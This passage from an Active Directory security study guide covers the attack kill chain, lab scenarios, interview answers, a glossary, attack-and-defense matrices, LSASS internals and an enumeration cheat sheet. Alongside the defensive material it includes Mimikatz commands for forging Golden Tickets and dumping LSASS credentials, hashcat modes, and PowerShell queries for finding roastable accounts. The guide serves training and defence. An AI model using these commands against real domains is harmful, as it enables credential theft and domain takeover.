    - Kerberoasting: Request service tickets, crack offline
    - AS-REP Roasting: Target pre-auth disabled accounts

  PHASE 4 — LATERAL MOVEMENT:
    Using stolen credentials, the attacker moves to other machines:
    - Pass-The-Hash: Use NTLM hash on other machines
    - OverPass-The-Hash: Convert hash to Kerberos TGT
    - Pass-The-Ticket: Inject stolen Kerberos tickets
    - Target machines where Domain Admins are logged in

  PHASE 5 — PRIVILEGE ESCALATION:
    Attacker escalates to Domain Admin:
    - Find a machine where DA is logged in
    - Extract DA hash from LSASS (Mimikatz)
    - Or: Kerberoast a service account that is DA
    - Or: Exploit AD CS misconfiguration
    - Or: Abuse ACL-based attack paths

  PHASE 6 — DOMAIN DOMINANCE:
    With Domain Admin access:
    - DCSync: Extract krbtgt and all hashes
    - Golden Ticket: Forge TGTs for persistent access
    - Silver Ticket: Forge access to specific services
    - Modify GPOs: Push malware domain-wide
    - Create backdoor admin accounts

  PHASE 7 — PERSISTENCE:
    Maintain long-term access:
    - Golden Ticket (lasts until krbtgt reset x2)
    - Silver Tickets on critical services
    - Skeleton Key (backdoor on DC)
    - Hidden admin accounts
    - Modified ACLs for DCSync rights
```

```mermaid
graph TD
    A["🎣 Phase 1: Initial Access<br/>Phishing, exploit, stolen creds"] --> B["🔍 Phase 2: Enumeration<br/>BloodHound, PowerView, LDAP"]
    B --> C["🔑 Phase 3: Credential Harvesting<br/>Mimikatz, Kerberoasting,<br/>AS-REP Roasting"]
    C --> D["🏃 Phase 4: Lateral Movement<br/>PTH, OPTH, PTT"]
    D --> E["⬆️ Phase 5: Privilege Escalation<br/>DA hash theft, ACL abuse"]
    E --> F["👑 Phase 6: Domain Dominance<br/>DCSync, Golden/Silver Ticket"]
    F --> G["🔒 Phase 7: Persistence<br/>Golden Ticket, Skeleton Key,<br/>Hidden admin accounts"]

    style A fill:#16213e,stroke:#e94560,color:#fff
    style B fill:#0f3460,stroke:#e94560,color:#fff
    style C fill:#533483,stroke:#e94560,color:#fff
    style D fill:#e94560,stroke:#1a1a2e,color:#fff
    style E fill:#e94560,stroke:#1a1a2e,color:#fff
    style F fill:#1a1a2e,stroke:#e94560,color:#fff
    style G fill:#1a1a2e,stroke:#e94560,color:#fff
```

---

# 23. Hands-On Labs & Scenarios

## 23.1 Lab Scenarios

```
HANDS-ON LAB SCENARIOS:

  LAB 1 — KERBEROASTING DETECTION:
  ─────────────────────────────────
    Setup: Create a service account with SPN and weak password.
    Attack: Use Rubeus to Kerberoast, crack with hashcat.
    Detection: Monitor Event ID 4769 for bulk TGS requests.
    Defense: Switch to gMSA, verify AES enforcement.

  LAB 2 — GOLDEN TICKET CREATION AND DETECTION:
  ──────────────────────────────────────────────
    Setup: Lab domain with DC, workstations, and admin accounts.
    Attack: DCSync to get krbtgt hash, forge Golden Ticket.
    Detection: Identify TGTs with 10-year lifetime in logs.
    Defense: Reset krbtgt twice, enable AES-only.

  LAB 3 — PASS-THE-HASH LATERAL MOVEMENT:
  ────────────────────────────────────────
    Setup: Multiple workstations sharing local admin password.
    Attack: Dump hashes with Mimikatz, PTH to other machines.
    Detection: Event ID 4624 Type 9, Event ID 4648.
    Defense: Deploy LAPS, enable Credential Guard.

  LAB 4 — AS-REP ROASTING:
  ─────────────────────────
    Setup: Create accounts with pre-auth disabled.
    Attack: Use GetNPUsers.py, crack AS-REP with hashcat.
    Detection: Event ID 4768 with pre-auth type 0.
    Defense: Enable pre-auth on all accounts, use honeypots.

  LAB 5 — DCSYNC DETECTION:
  ──────────────────────────
    Setup: Grant Replicating Directory Changes to a test account.
    Attack: DCSync from a workstation using Mimikatz.
    Detection: Event ID 4662 from non-DC source.
    Defense: Audit replication permissions, alert on non-DC sync.

  LAB 6 — FULL AD COMPROMISE SIMULATION:
  ───────────────────────────────────────
    Follow the complete kill chain from Phase 1 to Phase 7.
    Practice each attack technique and corresponding detection.
    Recommended platforms: HackTheBox, TryHackMe, DVAD, GOAD.
```

---

# 24. Interview Questions — Prove Your AD Mastery

## 24.1 Questions and Answers

```
AD SECURITY INTERVIEW QUESTIONS:

  Q1: What is Active Directory and why is it the #1 target?
  A1: AD is Microsoft's directory service that manages authentication,
      authorization, and policies for entire organizations. It is the
      #1 target because compromising a Domain Controller gives the
      attacker access to every user hash (NTDS.dit), the krbtgt hash
      (Golden Ticket), and every resource in the domain. Over 95% of
      Fortune 500 companies use AD.

  Q2: Explain the difference between NTLM and Kerberos.
  A2: NTLM uses challenge-response authentication with NTLM hashes.
      Kerberos uses ticket-based authentication via a KDC. Kerberos
      provides mutual authentication, supports AES, and enables SSO.
      NTLM has no mutual auth, uses weak crypto, and is vulnerable
      to relay attacks. Kerberos is the default since Windows 2000.

  Q3: What is a Golden Ticket?
  A3: A forged TGT created using the krbtgt hash. It allows the attacker
      to impersonate any user with any group membership. It persists until
      the krbtgt password is reset TWICE. Created with Mimikatz:
      kerberos::golden /user:Admin /krbtgt:HASH /domain:DOMAIN /sid:SID

  Q4: How does Kerberoasting work?
  A4: Any domain user requests a TGS for a service with an SPN. The
      ticket is encrypted with the service account's hash. The attacker
      cracks it offline. Defense: gMSAs, AES, strong passwords, monitoring.

  Q5: What is the difference between PTH, PTT, and OPTH?
  A5: PTH uses NTLM hash for NTLM auth. PTT steals existing Kerberos
      tickets. OPTH uses NTLM hash to request a Kerberos TGT (stealthier
      than PTH because it appears as normal Kerberos traffic).

  Q6: What is NTDS.dit and why is it critical?
  A6: NTDS.dit is the AD database file on every DC. It contains every
      user's NTLM hash, the krbtgt hash, group memberships, and domain
      configuration. Extracting it (via DCSync, shadow copy, or ntdsutil)
      gives complete domain compromise.

  Q7: How do you detect DCSync attacks?
  A7: Monitor Event ID 4662 (Directory Object Access) for replication
      requests from non-Domain Controller machines. Event ID properties
      include "Replicating Directory Changes" GUID.

  Q8: What is AS-REP Roasting?
  A8: Targets accounts with pre-auth disabled. Attacker requests AS-REP
      without proving identity, gets data encrypted with user's hash,
      cracks it offline. Unlike Kerberoasting which targets Step 3-4,
      AS-REP Roasting targets Step 1-2 of Kerberos.

  Q9: How do you remediate a Golden Ticket compromise?
  A9: Reset krbtgt password TWICE with a 10+ hour gap between resets.
      This invalidates all current and previous TGTs. Also investigate
      how the krbtgt hash was obtained and remediate that vector.

  Q10: What is the krbtgt account and why is it critical?
  A10: krbtgt is a built-in disabled account whose hash encrypts ALL
       TGTs in the domain. If compromised, the attacker can forge
       Golden Tickets. Its password must be reset every 180 days.

  Q11: How does Credential Guard protect against Mimikatz?
  A11: Credential Guard uses Virtualization-Based Security (VBS) to
       isolate credential storage in a separate process (LSAIso). Even
       with SYSTEM privileges, Mimikatz cannot access credentials stored
       in VBS because it runs in a separate virtual trust level.

  Q12: What is the tiered administration model?
  A12: Tier 0 (DCs), Tier 1 (servers), Tier 2 (workstations).
       Admin credentials from one tier NEVER used in another tier.
       Prevents credential theft from cascading (e.g., DA hash on
       workstation → workstation compromised → domain compromised).

  Q13: What is a Silver Ticket and how is it different from Golden?
  A13: A Silver Ticket is a forged service ticket (encrypted with a
       service account hash) for ONE specific service. Unlike a Golden
       Ticket (domain-wide access), it grants access to one service.
       Silver Tickets are stealthier because they don't contact the KDC.

  Q14: What is a gMSA and why does it prevent Kerberoasting?
  A14: Group Managed Service Account. Windows auto-manages a 120-char
       random password, rotated every 30 days. This password is
       computationally impossible to crack, making Kerberoasting useless.

  Q15: What are the critical Event IDs for AD security monitoring?
  A15: 4662 (DCSync), 4768 (TGT request - AS-REP Roasting/OPTH),
       4769 (TGS request - Kerberoasting), 4672 (special privileges),
       4624 Type 9 (PTH), 4648 (explicit creds), Sysmon 10 (LSASS access).
```

---

# 25. Comprehensive AD Security Glossary

## 25.1 Complete Glossary

```
ACTIVE DIRECTORY SECURITY GLOSSARY:

  ┌──────────────────────┬────────────────────────────────────────────────┐
  │ Term                 │ Definition                                      │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Active Directory     │ Microsoft directory service for Windows domain │
  │ (AD)                 │ networks. Manages authentication and policies. │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ AD DS                │ Active Directory Domain Services. Core AD     │
  │                      │ service handling authentication and directory. │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ AS                   │ Authentication Service. First component of    │
  │                      │ KDC. Verifies identity and issues TGTs.       │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ AS-REP               │ Authentication Service Response. Contains     │
  │                      │ TGT and session key. Target of AS-REP Roasting│
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ AS-REP Roasting      │ Attack cracking AS-REP of accounts with      │
  │                      │ pre-auth disabled to recover passwords.       │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ AS-REQ               │ Authentication Service Request. Client's     │
  │                      │ initial request to the KDC for a TGT.        │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Credential Guard     │ VBS-based protection isolating credentials   │
  │                      │ from LSASS. Defeats Mimikatz.                │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ DC                   │ Domain Controller. Server running AD DS.     │
  │                      │ Authenticates users, stores NTDS.dit.        │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ DCSync               │ Attack using replication protocol to extract │
  │                      │ password hashes remotely from a DC.          │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Domain               │ Core administrative boundary in AD. Contains │
  │                      │ users, computers, groups, and policies.      │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Forest               │ Top-level container and SECURITY BOUNDARY    │
  │                      │ in AD. Contains one or more domain trees.    │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ FSMO                 │ Flexible Single Master Operations. 5 roles   │
  │                      │ requiring single-master control.              │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Global Catalog       │ DC holding partial replica of all forest     │
  │                      │ objects. Used for forest-wide searches.       │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Golden Ticket        │ Forged TGT created with krbtgt hash.         │
  │                      │ Grants unlimited domain access.               │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ gMSA                 │ Group Managed Service Account. Auto-rotating │
  │                      │ 120-char password. Immune to Kerberoasting.  │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ GPO                  │ Group Policy Object. Security settings       │
  │                      │ applied to users/computers in OUs.           │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ KDC                  │ Key Distribution Center. Trusted third party │
  │                      │ in Kerberos. Contains AS and TGS services.   │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Kerberoasting        │ Attack cracking Kerberos service tickets     │
  │                      │ offline to recover service account passwords.│
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Kerberos             │ Ticket-based authentication protocol.        │
  │                      │ Default in AD since Windows 2000. Port 88.   │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ krbtgt               │ Built-in service account. Hash encrypts all  │
  │                      │ TGTs. Compromise = Golden Ticket attack.     │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ LAPS                 │ Local Administrator Password Solution.       │
  │                      │ Randomizes local admin passwords per machine.│
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ LSASS                │ Local Security Authority Subsystem Service.  │
  │                      │ Stores credentials in memory for SSO.        │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Mimikatz             │ Tool for extracting credentials, forging     │
  │                      │ tickets, and performing AD attacks.          │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ NTDS.dit             │ AD database file. Contains all domain user   │
  │                      │ hashes, groups, configuration. THE target.   │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ NTLM                 │ NT LAN Manager. Legacy challenge-response    │
  │                      │ authentication protocol. Replaced by Kerberos│
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ OPTH                 │ OverPass-The-Hash. Uses NTLM hash to request│
  │                      │ Kerberos TGT. Stealthier than PTH.          │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ OU                   │ Organizational Unit. Container for organizing│
  │                      │ objects and applying GPOs.                    │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ PAC                  │ Privilege Attribute Certificate. Contains    │
  │                      │ user SID and group memberships in tickets.   │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ PAW                  │ Privileged Access Workstation. Hardened      │
  │                      │ workstation only for administrative tasks.    │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Pre-Authentication   │ Kerberos mechanism requiring proof of        │
  │                      │ identity before issuing TGT.                 │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ PTH                  │ Pass-The-Hash. Uses NTLM hash to            │
  │                      │ authenticate without knowing password.       │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ PTT                  │ Pass-The-Ticket. Steals and injects existing │
  │                      │ Kerberos tickets from LSASS memory.          │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ RODC                 │ Read-Only Domain Controller. For branch      │
  │                      │ offices with limited physical security.      │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ SAM                  │ Security Account Manager. Local account      │
  │                      │ database on each Windows machine.            │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ SID                  │ Security Identifier. Unique identifier for   │
  │                      │ every security principal in AD.              │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ Silver Ticket        │ Forged service ticket using service account  │
  │                      │ hash. Access to ONE specific service.        │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ SPN                  │ Service Principal Name. Unique identifier    │
  │                      │ for a service instance. Target of Kerberoast.│
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ TGS                  │ Ticket Granting Service. Issues service      │
  │                      │ tickets to users with valid TGTs.            │
  ├──────────────────────┼────────────────────────────────────────────────┤
  │ TGT                  │ Ticket Granting Ticket. Master ticket in     │
  │                      │ Kerberos. Encrypted with krbtgt hash.        │
  └──────────────────────┴────────────────────────────────────────────────┘
```

---

# 26. Final Consolidated Review — The Big Picture

## 26.1 AD Attack and Defense Matrix

```
COMPLETE AD ATTACK AND DEFENSE MATRIX:

  ┌─────────────────────┬──────────────────────┬──────────────────────────┐
  │ Attack              │ What It Exploits     │ Primary Defense           │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Pass-The-Hash       │ NTLM hash = password │ Credential Guard, LAPS, │
  │ (PTH)               │ equivalent           │ disable NTLM, tiering   │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ OverPass-The-Hash   │ RC4 uses NTLM hash   │ Enforce AES, Credential │
  │ (OPTH)              │ as Kerberos key      │ Guard, Protected Users  │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Pass-The-Ticket     │ Tickets cached in    │ Credential Guard, LSA   │
  │ (PTT)               │ LSASS memory         │ Protection, short TGT   │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Kerberoasting       │ Service tickets      │ gMSAs, strong passwords,│
  │                     │ crackable offline     │ AES, monitor Event 4769 │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ AS-REP Roasting     │ Pre-auth disabled    │ Enable pre-auth on ALL, │
  │                     │ accounts             │ strong passwords,        │
  │                     │                      │ monitor Event 4768      │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Golden Ticket       │ krbtgt hash          │ Reset krbtgt x2, AES,  │
  │                     │ compromise           │ detect long-lived TGTs  │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Silver Ticket       │ Service account      │ PAC validation, gMSAs, │
  │                     │ hash compromise      │ rotate service passwords │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ DCSync              │ Replication rights   │ Audit permissions,      │
  │                     │ on non-DC accounts   │ monitor Event 4662     │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ NTDS.dit Extraction │ Physical/admin DC    │ Physical security,      │
  │                     │ access               │ BitLocker, tiered admin │
  ├─────────────────────┼──────────────────────┼──────────────────────────┤
  │ Mimikatz (general)  │ LSASS credential     │ Credential Guard, LSA  │
  │                     │ storage              │ Protection, EDR, debug │
  │                     │                      │ privilege restriction   │
  └─────────────────────┴──────────────────────┴──────────────────────────┘
```

## 26.2 Quick Reference — Kerberos Attack Summary

```
KERBEROS ATTACK QUICK REFERENCE:

  ┌─────────────────────┬────────────────────────────────────────────────┐
  │ Attack              │ Summary                                        │
  ├─────────────────────┼────────────────────────────────────────────────┤
  │ AS-REP Roasting     │ Pre-auth OFF → request AS-REP → crack hash  │
  │ Kerberoasting       │ Request TGS → extract ticket → crack offline │
  │ Golden Ticket       │ krbtgt hash → forge ANY TGT → domain admin   │
  │ Silver Ticket       │ Service hash → forge service ticket → access │
  │ Pass-The-Ticket     │ Steal ticket from LSASS → inject → access    │
  │ OverPass-The-Hash   │ NTLM hash → request Kerberos TGT → stealth  │
  │ Pass-The-Hash       │ NTLM hash → NTLM auth → lateral movement    │
  │ DCSync              │ Replication rights → extract ANY hash remotely│
  └─────────────────────┴────────────────────────────────────────────────┘
```

## 26.3 Quick Reference — Tool Comparison

```
AD ATTACK TOOL COMPARISON:

  ┌────────────────┬──────────────────────────────────────────────────────┐
  │ Tool           │ Primary Use                                          │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ Mimikatz       │ Credential extraction, ticket forging, PTH/PTT/OPTH│
  │                │ THE essential AD attack tool. Windows-based.        │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ Rubeus         │ Kerberos abuse: Kerberoast, AS-REP Roast, ticket   │
  │                │ requests, PTT. Written in C#.                      │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ Impacket       │ Python library for network protocols. Includes     │
  │                │ secretsdump, GetUserSPNs, GetNPUsers, psexec.      │
  │                │ THE essential tool from Linux.                      │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ BloodHound     │ AD attack path mapping and visualization.          │
  │                │ Uses graph theory to find paths to Domain Admin.   │
  │                │ Essential for enumeration and planning.             │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ PowerView      │ PowerShell-based AD enumeration and exploitation.  │
  │                │ Part of PowerSploit. Enumerates users, groups, ACLs│
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ CrackMapExec   │ Swiss army knife for network pentesting.           │
  │                │ PTH, command execution, enumeration across network.│
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ Hashcat        │ GPU-based password cracking. Modes: 13100 (Kerb),  │
  │                │ 18200 (AS-REP), 1000 (NTLM hash).                 │
  ├────────────────┼──────────────────────────────────────────────────────┤
  │ John the Ripper│ CPU-based password cracking. Supports Kerberos     │
  │                │ and NTLM hash formats.                              │
  └────────────────┴──────────────────────────────────────────────────────┘
```

## 26.4 Defense Priority Matrix

```
DEFENSE IMPLEMENTATION PRIORITY:

  IMMEDIATE (Deploy Now):
  ┌───┬──────────────────────────────────────────────────────────────┐
  │ 1 │ Enable Credential Guard on all supported systems           │
  │ 2 │ Enable LSA Protection (RunAsPPL) everywhere                │
  │ 3 │ Deploy LAPS for local admin passwords                      │
  │ 4 │ Add privileged accounts to Protected Users group           │
  │ 5 │ Enable pre-auth on ALL accounts (fix AS-REP Roasting)     │
  └───┴──────────────────────────────────────────────────────────────┘

  SHORT-TERM (Within 30 days):
  ┌───┬──────────────────────────────────────────────────────────────┐
  │ 6 │ Implement tiered administration model                      │
  │ 7 │ Migrate service accounts to gMSAs                          │
  │ 8 │ Enable AES Kerberos encryption, begin disabling RC4       │
  │ 9 │ Reset krbtgt password (twice, with proper procedure)       │
  │10 │ Audit Replicating Directory Changes permissions            │
  └───┴──────────────────────────────────────────────────────────────┘

  MEDIUM-TERM (Within 90 days):
  ┌───┬──────────────────────────────────────────────────────────────┐
  │11 │ Deploy SIEM with AD-specific detection rules               │
  │12 │ Create honeypot accounts for attack detection              │
  │13 │ Restrict NTLM via GPO (audit mode first)                  │
  │14 │ Enable SMB Signing domain-wide                             │
  │15 │ Deploy Privileged Access Workstations (PAWs)               │
  └───┴──────────────────────────────────────────────────────────────┘

  ONGOING:
  ┌───┬──────────────────────────────────────────────────────────────┐
  │16 │ Regular BloodHound analysis of attack paths                │
  │17 │ Quarterly krbtgt password rotation                         │
  │18 │ Continuous monitoring of critical Event IDs                │
  │19 │ Regular review of privileged group memberships             │
  │20 │ Penetration testing of AD environment                      │
  └───┴──────────────────────────────────────────────────────────────┘

  "Active Directory security is not a project — it is a PROCESS.
   The attacker only needs to succeed ONCE. The defender must
   succeed EVERY TIME."
```

---

# 27. Master Architecture — How Everything Connects

## 27.1 Active Directory Complete Architecture Map

```mermaid
graph TD
    subgraph FOREST["🌲 ACTIVE DIRECTORY FOREST"]
        subgraph DOMAIN["🏰 corp.com DOMAIN"]
            DC1["🏛️ DC01<br/>Domain Controller<br/>KDC + NTDS.dit"]
            DC2["🏛️ DC02<br/>Domain Controller<br/>KDC + NTDS.dit"]
            
            subgraph SERVICES["Services"]
                SQL["🗄️ SQL Server<br/>SPN: MSSQLSvc/sql"]
                WEB["🌐 Web Server<br/>SPN: HTTP/web"]
                FILE["📁 File Server<br/>SPN: CIFS/files"]
            end
            
            subgraph USERS["Users & Workstations"]
                WS1["💻 Workstation 1"]
                WS2["💻 Workstation 2"]
                U1["👤 Domain User"]
                DA["👑 Domain Admin"]
            end
        end
    end

    U1 -->|"1. AS-REQ<br/>(Pre-Auth)"| DC1
    DC1 -->|"2. AS-REP<br/>(TGT)"| U1
    U1 -->|"3. TGS-REQ<br/>(TGT + SPN)"| DC1
    DC1 -->|"4. TGS-REP<br/>(Service Ticket)"| U1
    U1 -->|"5. AP-REQ<br/>(Service Ticket)"| SQL

    DC1 <-->|"Replication<br/>(NTDS.dit sync)"| DC2

    style FOREST fill:#0a0a1a,stroke:#e94560,color:#fff
    style DOMAIN fill:#1a1a2e,stroke:#e94560,color:#fff
    style DC1 fill:#e94560,stroke:#fff,color:#fff
    style DC2 fill:#e94560,stroke:#fff,color:#fff
```

## 27.2 Complete Attack Surface Map

```
ACTIVE DIRECTORY — COMPLETE ATTACK SURFACE MAP:

  Every step of Kerberos authentication has an attack:

  ┌─────────────────────────────────────────────────────────────────────┐
  │                                                                      │
  │  [USER]                                                              │
  │    │                                                                 │
  │    │ AS-REQ ──────────────────┐                                     │
  │    │ (Step 1)                 │                                     │
  │    │                          │  ⚔️ AS-REP Roasting                 │
  │    │                          │     (if pre-auth disabled,           │
  │    │                          │      crack AS-REP offline)          │
  │    │                          ▼                                     │
  │    │ AS-REP ◄─────────────── [KDC/AS]                              │
  │    │ (Step 2) Contains TGT                                          │
  │    │                                                                 │
  │    │ ⚔️ Pass-The-Ticket       ⚔️ Golden Ticket                     │
  │    │    (steal TGT from        (forge TGT with                     │
  │    │     LSASS memory)          krbtgt hash)                       │
  │    │                                                                 │
  │    │ TGS-REQ ─────────────────┐                                    │
  │    │ (Step 3) Presents TGT    │                                    │
  │    │                          │                                     │
  │    │                          ▼                                     │
  │    │ TGS-REP ◄─────────────── [KDC/TGS]                           │
  │    │ (Step 4) Contains                                              │
  │    │ Service Ticket           ⚔️ Kerberoasting                     │
  │    │                             (crack service ticket offline)     │
  │    │                                                                 │
  │    │ ⚔️ Silver Ticket         ⚔️ Pass-The-Ticket                   │
  │    │    (forge service ticket     (steal service ticket             │
  │    │     with service hash)       from LSASS memory)               │
  │    │                                                                 │
  │    │ AP-REQ ──────────────────┐                                    │
  │    │ (Step 5) Presents        │                                     │
  │    │ Service Ticket           ▼                                     │
  │    │                       [SERVICE]                                 │
  │    │ AP-REP ◄─────────────                                         │
  │    │ (Step 6) Mutual Auth                                           │
  │    │                                                                 │
  │  [USER HASH]                  [NTDS.dit]                           │
  │    │                            │                                    │
  │    │ ⚔️ Pass-The-Hash           │ ⚔️ DCSync                        │
  │    │    (use NTLM hash for      │    (replicate hashes remotely)   │
  │    │     NTLM authentication)   │                                    │
  │    │                            │ ⚔️ Volume Shadow Copy            │
  │    │ ⚔️ OverPass-The-Hash       │    (copy database file)          │
  │    │    (use NTLM hash to       │                                    │
  │    │     request Kerberos TGT)  │ ⚔️ NTDSUTIL IFM                  │
  │    │                            │    (create media backup)          │
  │    │                            │                                    │
  └─────────────────────────────────────────────────────────────────────┘
```

## 27.3 LSASS Memory — The Attacker's Treasure Chest

```
LSASS (Local Security Authority Subsystem Service) DEEP DIVE:

  LSASS is the Windows process that handles authentication.
  For Single Sign-On (SSO), LSASS CACHES credentials in memory.

  WHAT LSASS STORES IN MEMORY:
  ┌──────────────────────┬────────────────────────────────────────────┐
  │ Credential Type      │ When Present / Details                     │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ NTLM Hash            │ Always present after interactive logon.   │
  │ (NT Hash)            │ Used for NTLM auth and Pass-The-Hash.    │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Kerberos TGT         │ Present after domain authentication.      │
  │                      │ Used for SSO. Stolen via Pass-The-Ticket. │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Kerberos Service     │ Present after accessing a service.        │
  │ Tickets              │ One per service accessed.                  │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Kerberos Keys        │ AES128, AES256, RC4 keys derived from    │
  │                      │ password. Used for OverPass-The-Hash.     │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ WDigest Password     │ PLAINTEXT password! Present on Windows 7  │
  │ (PLAINTEXT!)         │ and Server 2008 R2 by default.            │
  │                      │ Disabled by default since Win 8.1/2012R2. │
  │                      │ Check: UseLogonCredential registry value. │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ DPAPI Master Keys    │ Used to decrypt user's encrypted data     │
  │                      │ (Chrome passwords, saved creds, etc.)     │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Cached Domain Creds  │ msCache2 hashes of last N domain logons.  │
  │                      │ Allows offline logon. Crackable (slowly). │
  └──────────────────────┴────────────────────────────────────────────┘

  CREDENTIAL LIFECYCLE IN LSASS:
    1. User types password at logon screen
    2. LSASS receives password, computes NTLM hash
    3. LSASS sends AS-REQ, receives TGT → stores in memory
    4. User accesses file share → LSASS requests Service Ticket
    5. Service Ticket stored in memory
    6. On WDigest-enabled systems, PLAINTEXT stored too
    7. All of this sits in memory until logoff or reboot
    8. Mimikatz reads ALL of this with sekurlsa::logonpasswords

  LSASS PROTECTION HIERARCHY (weakest to strongest):
    Level 0: No protection (default on older systems)
             → Mimikatz works perfectly
    Level 1: RunAsPPL (Protected Process Light)
             → Blocks unsigned code from LSASS access
             → Can be bypassed with signed vulnerable drivers
    Level 2: Credential Guard (VBS isolation)
             → Credentials in separate virtual trust level
             → Mimikatz CANNOT access VBS memory
             → THE recommended defense
```

## 27.4 The Relationship Between All 19 Topics

```mermaid
graph TD
    AD["🏢 Active Directory"] --> DOM["🏰 Domain"]
    DOM --> DC["🏛️ Domain Controller"]
    DC --> NTDS["🗄️ NTDS.dit"]
    DC --> KDC["🔐 KDC"]
    
    KDC --> AS["🎫 AS"]
    KDC --> TGS_SVC["🎫 TGS"]
    
    AS -->|"Issues"| TGT["🎟️ TGT"]
    TGS_SVC -->|"Issues"| ST["🎟️ Service Ticket"]
    
    DC -->|"Supports"| NTLM["🔑 NTLM Protocol"]
    DC -->|"Supports"| KERB["🔑 Kerberos Protocol"]
    
    NTLM -->|"Vulnerable to"| PTH["⚔️ Pass-The-Hash"]
    PTH -->|"Stealthier via"| OPTH["⚔️ OverPass-The-Hash"]
    
    AS -->|"Produces"| ASREP["📨 AS-REP"]
    ASREP -->|"Exploited by"| ASREP_R["⚔️ AS-REP Roasting"]
    
    ST -->|"Exploited by"| KERBROAST["⚔️ Kerberoasting"]
    
    NTDS -->|"Contains krbtgt hash"| GT["⚔️ Golden Ticket"]
    NTDS -->|"Contains svc hash"| SVT["⚔️ Silver Ticket"]
    
    TGT -->|"Stolen via"| PTT["⚔️ Pass-The-Ticket"]
    
    MIMI["🔧 Mimikatz"] -->|"Enables"| PTH
    MIMI -->|"Enables"| PTT
    MIMI -->|"Enables"| GT
    MIMI -->|"Enables"| SVT
    MIMI -->|"Enables"| OPTH
    MIMI -->|"Extracts"| NTDS

    style AD fill:#1a1a2e,stroke:#e94560,color:#fff
    style MIMI fill:#e94560,stroke:#1a1a2e,color:#fff
    style GT fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style SVT fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style PTH fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style OPTH fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style KERBROAST fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style ASREP_R fill:#ff6b6b,stroke:#1a1a2e,color:#fff
    style PTT fill:#ff6b6b,stroke:#1a1a2e,color:#fff
```

---

# 28. Penetration Testing Cheat Sheets

## 28.1 AD Enumeration Cheat Sheet

```
AD ENUMERATION — QUICK REFERENCE CHEAT SHEET:

  DOMAIN INFORMATION:
  ┌───────────────────────────────────────────────────────────────────┐
  │ Get current domain         │ Get-ADDomain                       │
  │ Get domain SID             │ Get-ADDomain | Select DomainSID    │
  │ Get domain controllers     │ Get-ADDomainController -Filter *   │
  │ Get domain functional level│ (Get-ADDomain).DomainMode          │
  │ Get forest info            │ Get-ADForest                        │
  │ Get trust relationships    │ Get-ADTrust -Filter *               │
  └───────────────────────────────────────────────────────────────────┘

  USER ENUMERATION:
  ┌───────────────────────────────────────────────────────────────────┐
  │ All domain users           │ Get-ADUser -Filter *                │
  │ Domain Admins              │ Get-ADGroupMember "Domain Admins"  │
  │ Enterprise Admins          │ Get-ADGroupMember "Enterprise Admins│
  │ Users with SPNs            │ Get-ADUser -Filter                 │
  │ (Kerberoast targets)       │   {ServicePrincipalName -ne "$null"}│
  │ Users with pre-auth OFF    │ Get-ADUser -Filter                 │
  │ (AS-REP Roast targets)     │   {DoesNotRequirePreAuth -eq $true}│
